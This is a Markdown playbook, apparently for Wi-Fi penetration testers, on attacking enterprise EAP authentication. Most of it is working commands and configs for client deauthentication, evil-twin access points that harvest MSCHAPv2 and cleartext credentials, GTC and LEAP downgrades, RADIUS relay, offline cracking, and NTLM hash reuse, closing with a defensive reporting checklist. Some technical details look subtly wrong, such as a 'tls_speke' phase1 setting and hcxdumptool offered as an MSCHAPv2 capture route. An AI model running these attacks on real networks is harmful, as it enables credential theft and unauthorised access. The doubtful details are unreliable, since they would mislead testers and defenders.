# EAP Methods and Attacks — Field Playbook

## EAP model quick reference

**When to use:** Before selecting any attack, classify the exchange. EAP is only a framing layer; security comes from the outer method, the inner (phase-2) method, server-certificate validation, crypto-binding, and the supplicant profile.

| Outer method | Outer TLS tunnel | Typical inner (phase-2) | Server authentication | Crypto-binding | Practical consequence |
|---|---|---|---|---|---|
| PEAP | Yes | MSCHAPv2 / GTC / PAP | Client validates server cert | Not inherent | Rogue AP works if the client does not validate the server cert |
| EAP-TTLS | Yes | PAP / CHAP / MSCHAPv2 | Client validates server cert | Not defined for TTLSv0 | Rogue AP works if the client does not validate the server cert |
| EAP-TLS | Yes (client cert required) | None (certificate only) | Mutual | N/A | Only usable with a valid client cert/key pair |
| LEAP | No | MSCHAPv1 | None (no server auth) | None | Trivially interceptable; MS-CHAPv1 → NTLM |
| FAST | Yes (tunneled, PAC-based) | MSCHAPv2 | PAC provisioned | Optional | Unprovisioned client cannot use FAST |
| TEAP | Yes | EAP-inner | Mutual | Required by the method | Relay/substitution resisted only when enforced |

Three invariants to keep straight:

1. The outer identity is transmitted before TLS and stays visible unless an anonymous outer identity is used.
2. EAP messages ride in EAPOL between supplicant and AP, and are usually relayed inside RADIUS to the authentication server.
3. Crypto-binding ties the inner result to the outer tunnel. TEAP mandates it; TTLSv0 does not define it, so TTLSv0 is relay-friendly by construction.

## Tooling baseline

**When to use:** Any EAP engagement. Establish capture + cracking + rogue-AP capability before touching the target.

| Tool | Purpose | Precondition |
|---|---|---|
| `airmon-ng` / `airodump-ng` / `aireplay-ng` | Channel control, deauth | aircrack-ng installed; monitor-mode NIC |
| `hcxdumptool` | Capture EAP/PMKID handshake material | v6+ CLI (`--enable_status=3`); monitor-mode NIC |
| `hcxpcapngtool` | pcapng → hashcat 22000 | hcxtools, version matching the capture |
| `hashcat` | Offline cracking | build ≥ 6.0 for hash mode `22000` |
| `hostapd-wpe` | Rogue EAP AP | patched hostapd build |
| `eaphammer` | Rogue AP + capture + relay | Python 3.9+; second interface in AP mode |
| `wpa_supplicant` | Supplicant-side EAP manipulation | any distro build |
| `asleap` | LEAP / NetNTLM cracking | legacy MS-CHAPv1 only |
| `tcpreplay` | Session replay on an isolated interface | test-only interface |

```bash
sudo apt install hcxtools hashcat aircrack-ng hostapd-wpe asleap tcpreplay
git clone https://github.com/s0lst1c3/eaphammer && cd eaphammer && sudo ./kali-setup
```

Confirm capability before starting:

```bash
iw list | grep -A10 "Supported interface modes"   # monitor mode present?
iw list | grep -A5 "Supported interface modes"    # AP mode present?
hcxdumptool -h | head -5                           # v6+ syntax?
hashcat -h | grep 22000                            # hash mode present?
```

## Reconnaissance of the EAP configuration

**When to use:** An SSID/AP is in range and you need the method, inner method, and credential type before choosing an attack.

1. Put the radio into monitor mode on the target channel.

```bash
sudo airmon-ng start wlan0
sudo airodump-ng -c <channel> --bssid <AP_MAC> -w eaprecon wlan0mon
```

2. Force a full EAP exchange by deauthenticating a client.

```bash
sudo aireplay-ng -0 3 -a <AP_MAC> -c <CLIENT_MAC> wlan0mon
```

3. Read the capture in Wireshark: EAP Request/Response identity and Type fields; the inner method inside the TLS tunnel (decrypt only if server key material is known); the ClientHello TLS version; and client certificate-warning behaviour.

4. Record the result before acting.

| Field | Where to read it | Consequence |
|---|---|---|
| Outer EAP type | EAP-Request/Identity | PEAP / TTLS / EAP-TLS / LEAP / FAST / TEAP |
| Inner method | Inside the TLS tunnel | MSCHAPv2 → credential capture; GTC/PAP → cleartext |
| Realm | Outer identity suffix | Rogue AP must spoof the NAI realm |
| Anonymous outer identity | Request identity prefix | Absent → real usernames leak during recon |
| Server-cert validation | Client behaviour on an untrusted cert | Not enforced → rogue AP viable |
| Client-cert validation | EAP-TLS exchange | If skipped, EAP-TLS is not mutual auth |
| TLS version | ClientHello | TLS 1.0/1.1 → downgrade exposure |

5. A client that accepts any server certificate is a reportable finding on its own.

## Review of local hostapd EAP user files

**When to use:** You have shell access to a host running hostapd with the integrated EAP server (`eap_server=1`). Precondition: local account on that host; the config and the referenced file must exist and be readable by your account.

1. Locate the configuration and the user file it points at.

```bash
grep -rn "eap_server\|eap_user_file" /etc/hostapd/ /usr/local/etc/hostapd/ 2>/dev/null
```

2. Check ownership and permissions of the referenced file.

```bash
ls -l /etc/hostapd/hostapd.eap_user
stat -c '%U %G %a %n' /etc/hostapd/hostapd.eap_user
```

3. Classify entries without dumping secrets. Field 1 is the identity (or `*` wildcard), field 2 the EAP method; a quoted value or password hash in a phase-2 position (`[2]`) is a credential, while a quoted phase-1 value, a hash, and a TLS certificate entry mean something different.

```bash
awk 'NF>=2 {printf "line %d: id=%s method=%s has_phase2=%s\n", NR, $1, $2, ($0 ~ /\[2\]/ ? "yes" : "no")}' /etc/hostapd/hostapd.eap_user
```

4. Interpret each class: phase-2 passwords authenticate to the configured EAP service only; reuse against local accounts or other services requires independent verification. Never paste secret values into logs, tickets, or reports — record only identity, method, and file path.

5. Check the host's other roles for the same credential store (VPN, mail, AD bind) before concluding impact.

## Building EAP method labs

**When to use:** You need a runnable client/AP pair to compare exchanges method by method, or to test a rogue AP safely. Precondition: two NICs (one monitor, one AP mode), `hostapd` or `hostapd-wpe` installed, a CA and server certificate/key issued for the lab. Change one EAP method at a time so the exchange and the information exposed by each method are comparable.

1. Issue lab credentials. The CN must match the name the client validates.

```bash
mkdir -p /tmp/eap-lab && cd /tmp/eap-lab
openssl req -x509 -newkey rsa:2048 -keyout srv.key -out srv.crt -days 30 -nodes \
  -subj "/C=US/ST=CA/L=SF/O=Corp/CN=radius.corp.local"
```

2. Base hostapd configuration, reused across methods.

```bash
cat > hostapd.conf <<'EOF'
interface=wlan1
driver=nl80211
ssid=EAP-LAB
hw_mode=g
channel=6
ieee8021x=1
eap_server=1
eap_user_file=/tmp/eap-lab/hostapd.eap_user
ca_cert=/tmp/eap-lab/srv.crt
server_cert=/tmp/eap-lab/srv.crt
private_key=/tmp/eap-lab/srv.key
EOF
```

3. Select the phase-1 method per lab by editing only the user file, then start the AP.

```bash
# PEAP with MSCHAPv2 as the inner method
cat > hostapd.eap_user <<'EOF'
* PEAP
"alice" MSCHAPV2 "labpassword"
EOF
sudo hostapd /tmp/eap-lab/hostapd.conf -f /tmp/eap-lab/hostapd.log
```

```bash
# TTLS with PAP as the inner method
cat > hostapd.eap_user <<'EOF'
* TTLS
"bob" TTLS-PAP "labpassword"
EOF
```

```bash
# LEAP (no server authentication, MS-CHAPv1)
cat > hostapd.eap_user <<'EOF'
* LEAP
"carol" LEAP "labpassword"
EOF
```

```bash
# EAP-TLS: no password, client certificate required
cat > hostapd.eap_user <<'EOF'
* TLS
"dave" TLS
EOF
```

4. Connect a client and confirm the negotiated method.

```bash
cat > wpa.conf <<'EOF'
network={
  ssid="EAP-LAB"
  key_mgmt=WPA-EAP
  eap=PEAP
  identity="alice"
  password="labpassword"
  ca_cert="/tmp/eap-lab/srv.crt"
  phase1="tls_speke"
}
EOF
sudo wpa_supplicant -i wlan0 -c /tmp/eap-lab/wpa.conf -D nl80211 -dd
```

5. Repeat with `eap=TTLS`, `eap=LEAP`, `eap=TLS` (plus `client_cert`/`private_key` for EAP-TLS) and with a RADIUS backend (`radius_server`, `radius_server_port`, `radius_secret` in the hostapd config). Capture each exchange and diff the request/response sequences.

```bash
sudo tcpdump -i wlan1 -w lab.pcap 'eap'
```

## Rogue AP with EAP credential harvesting (hostapd-wpe)

**When to use:** Target runs PEAP/MSCHAPv2, TTLS/MSCHAPv2, or LEAP and clients do not pin the RADIUS server certificate. Not applicable to EAP-TLS mutual certificate authentication.

1. Confirm a monitor-mode NIC plus a second managed NIC (or one NIC in AP mode and one capturing).
2. Build the rogue AP config with a generic self-signed cert.

```bash
mkdir -p /tmp/wpe && cd /tmp/wpe
openssl req -x509 -newkey rsa:2048 -keyout srv.key -out srv.crt -days 30 -nodes \
  -subj "/C=US/ST=CA/L=SF/O=Corp/CN=radius.corp.local"
cat > hostapd-wpe.conf <<'EOF'
interface=wlan1
driver=nl80211
ssid=<TARGET_SSID>
channel=<channel>
hw_mode=g
auth_algs=1
wpa=2
wpa_key_mgmt=WPA-EAP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/tmp/wpe/hostapd-wpe.eap_user
ca_cert=/tmp/wpe/srv.crt
server_cert=/tmp/wpe/srv.crt
private_key=/tmp/wpe/srv.key
EOF
cat > hostapd-wpe.eap_user <<'EOF'
* PEAP,TTLS,TLS,LEAP,MD5
"t" TTLS-PAP,TTLS-CHAP,TTLS-MSCHAP,TTLS-MSCHAPV2,MSCHAPV2,MD5,PAP "t"
EOF
```

3. Raise TX power so the twin outshouts the legitimate AP.

```bash
sudo iwconfig wlan1 txpower 30
```

4. Start the rogue AP and watch credentials land in the log.

```bash
sudo hostapd-wpe hostapd-wpe.conf -f /tmp/wpe/creds.log
```

5. Force clients over.

```bash
sudo aireplay-ng -0 5 -a <AP_MAC> wlan1
```

6. Harvested output contains MSCHAPv2 challenge/response pairs, and cleartext where the inner method is PAP or DIGEST-MD5.

```
username: CORP\bob  challenge: a1b2...  response: 9f8e...
```

7. Crack the MSCHAPv2 pair offline.

```bash
asleap -C <challenge> -R <response> -W /usr/share/wordlists/rockyou.txt
```

8. Note the asymmetry: a challenge/response pair plus a known username makes MS-CHAPv2 reversible without a dictionary; a successful crack also yields the NT hash for reuse outside Wi-Fi.

## Rogue AP capture and relay (eaphammer)

**When to use:** PEAP or TTLS is in use, you need a faster workflow than hostapd-wpe, or you need GTC downgrade and captive-portal chaining.

1. Verify the interface can do AP mode.

```bash
iw list | grep -A5 "Supported interface modes"
```

2. Start a credential-harvesting rogue AP.

```bash
sudo eaphammer -i wlan1 --channel 6 --auth wpa-eap --essid <TARGET_SSID> \
  --creds --negotiate balanced
```

3. Force a downgrade to GTC (cleartext user + password for PEAP clients that support GTC).

```bash
sudo eaphammer -i wlan1 --channel 6 --auth wpa-eap --essid <TARGET_SSID> \
  --creds --negotiate weakest --gtc-downgrade
```

4. Chain a captive portal to also harvest a PSK or corporate password.

```bash
sudo eaphammer -i wlan1 --channel 6 --auth wpa-eap --essid <TARGET_SSID> \
  --creds --captive-portal --portal-type wifi
```

5. Relay EAP toward the legitimate RADIUS backend. Precondition: the real AP's RADIUS server must be reachable from your position and the shared secret must be known or guessed.

```bash
sudo eaphammer -i wlan1 --channel 6 --auth wpa-eap --essid <TARGET_SSID> \
  --eap-relay --radius-server <RADIUS_IP> --radius-secret <SECRET>
```

6. Cross-check: TTLSv0 lacks the crypto-binding that TEAP mandates, so a successful relay against TTLSv0 is a direct finding.

## MS-CHAPv2 capture and offline cracking (hcxdumptool)

**When to use:** You can observe EAPOL/EAP exchanges and want an offline-crackable artifact without running a rogue AP.

1. Capture with hcxdumptool v6+.

```bash
sudo hcxdumptool -i wlan0 -w eap.pcapng --enable_status=3
```

2. Force clients to reassociate so a full EAP run occurs.

```bash
sudo aireplay-ng -0 3 -a <AP_MAC> wlan0mon
```

3. Convert to hashcat format.

```bash
hcxpcapngtool -o eap.22000 -E essid_list eap.pcapng
```

4. Crack with a wordlist or a mask.

```bash
hashcat -m 22000 eap.22000 /usr/share/wordlists/rockyou.txt
hashcat -m 22000 eap.22000 -a 3 ?u?l?l?l?l?d?d?d?d
```

5. Scope limit: hash mode `22000` covers PMKID and EAPOL. MS-CHAPv2 pairs inside the TLS tunnel are not extractable this way — use the rogue-AP path for those.

## LEAP downgrade and attack

**When to use:** The AP advertises LEAP (Cisco legacy) or you can influence negotiation. LEAP provides no server authentication and uses MS-CHAPv1.

1. Confirm LEAP in the capture (EAP type `17`).
2. Offer LEAP from the rogue AP and collect the challenge/response.

```bash
sudo eaphammer -i wlan1 --channel 6 --auth wpa-eap --essid <TARGET_SSID> --creds
```

3. Crack with a dictionary.

```bash
asleap -C <challenge> -R <response> -W /usr/share/wordlists/rockyou.txt
```

4. Escalate: MS-CHAPv1 responses are NTLM hashes — test reuse against domain services if the identity is a domain account.

## EAP-TLS and certificate-based methods

**When to use:** The target requires client certificates. Viable only with a valid client cert/key pair (compromised endpoint, leaked PFX, mis-issued CA).

| Goal | Action | Limitation |
|---|---|---|
| Test client-cert validation | Present a self-signed cert in EAP-TLS | Rejected if the server checks the chain |
| Test server-cert validation | Rogue AP with a CA-signed cert for the wrong CN | Works only if the client skips validation |
| Extract a client cert from a compromised host | `certutil -exportPFX` on Windows | Requires admin on the endpoint |
| Reuse an extracted cert | Feed it into a `wpa_supplicant` profile | Fails under server-side pinning or session-resumption lockdown |

```bash
cat > tls.conf <<'EOF'
network={
  ssid="<TARGET_SSID>"
  key_mgmt=WPA-EAP
  eap=TLS
  identity="<identity>"
  private_key="/tmp/client.key"
  client_cert="/tmp/client.crt"
  ca_cert="/tmp/ca.crt"
}
EOF
sudo wpa_supplicant -i wlan0 -c tls.conf -D nl80211
```

A client that accepts an arbitrary CA makes EAP-TLS mutual authentication effectively unenforced — reportable on its own.

## Downgrade and negotiation manipulation

**When to use:** Client and AP support multiple methods and you want the weakest one served.

1. Enumerate supported methods from beacon/probe responses and from the client's EAP-Response/NAK.
2. Offer only the weak method in the rogue AP config.

```bash
sed -i 's/^\* PEAP,TTLS,TLS,LEAP,MD5/* LEAP,MD5/' hostapd-wpe.eap_user
```

3. Or force an inner-method downgrade from eaphammer (`--negotiate weakest`, `--gtc-downgrade`).
4. Verify the client actually selected the weak method.

```bash
sudo tcpdump -i wlan1 -w downgrade.pcap 'eap'
tshark -r downgrade.pcap -Y 'eap.type' -T fields -e eap.type
```

5. Record the accepted method. A client that accepts MD5, LEAP, or GTC is a reportable weakness.

## Session replay and ticket abuse

**When to use:** You want to reuse a captured EAP session or check whether session resumption is exploitable.

1. Capture a full EAP session (`hcxdumptool`, or `tcpdump` output in pcapng).
2. Check whether TLS record sequences are replayable — TLS 1.3 early data and nonce-reuse protection block replay.
3. Replay on an isolated test interface, or relay live with eaphammer as shown above.

```bash
sudo tcpreplay -i wlan1 --loop=1 eap_session.pcap
```

4. Flag TLS-ticket session resumption: a stolen ticket lets an attacker re-enter without credentials.

## Reporting checklist

**When to use:** End of engagement — convert observations into defensive actions.

| Finding | Evidence to attach | Recommended control |
|---|---|---|
| Client ignores the server certificate | Rogue AP accepted, credential captured | Enforce CA validation and certificate pinning |
| MSCHAPv2 in use | Captured challenge/response | Migrate to EAP-TLS, or EAP-TTLS with certificate validation |
| LEAP/MD5 accepted | Downgrade capture | Disable legacy methods at the authenticator |
| Cleartext GTC downgrade | Captured cleartext credentials | Disable GTC / inner PAP |
| RADIUS secret accepted unauthenticated | Successful relay | Rotate the shared secret; enable RADIUS over TLS |
| No anonymous outer identity | Identity leak in capture | Enforce an anonymous outer identity |
| TLS 1.0/1.1 accepted | ClientHello capture | Require TLS 1.2+ |
| Inner exchange relayed/substituted | Successful TTLSv0 relay | Require crypto-binding (as TEAP does) or EAP-TLS |
| Readable hostapd `eap_user` file | File path + permissions | Restrict to root, mode 0600, no plaintext phase-2 passwords |
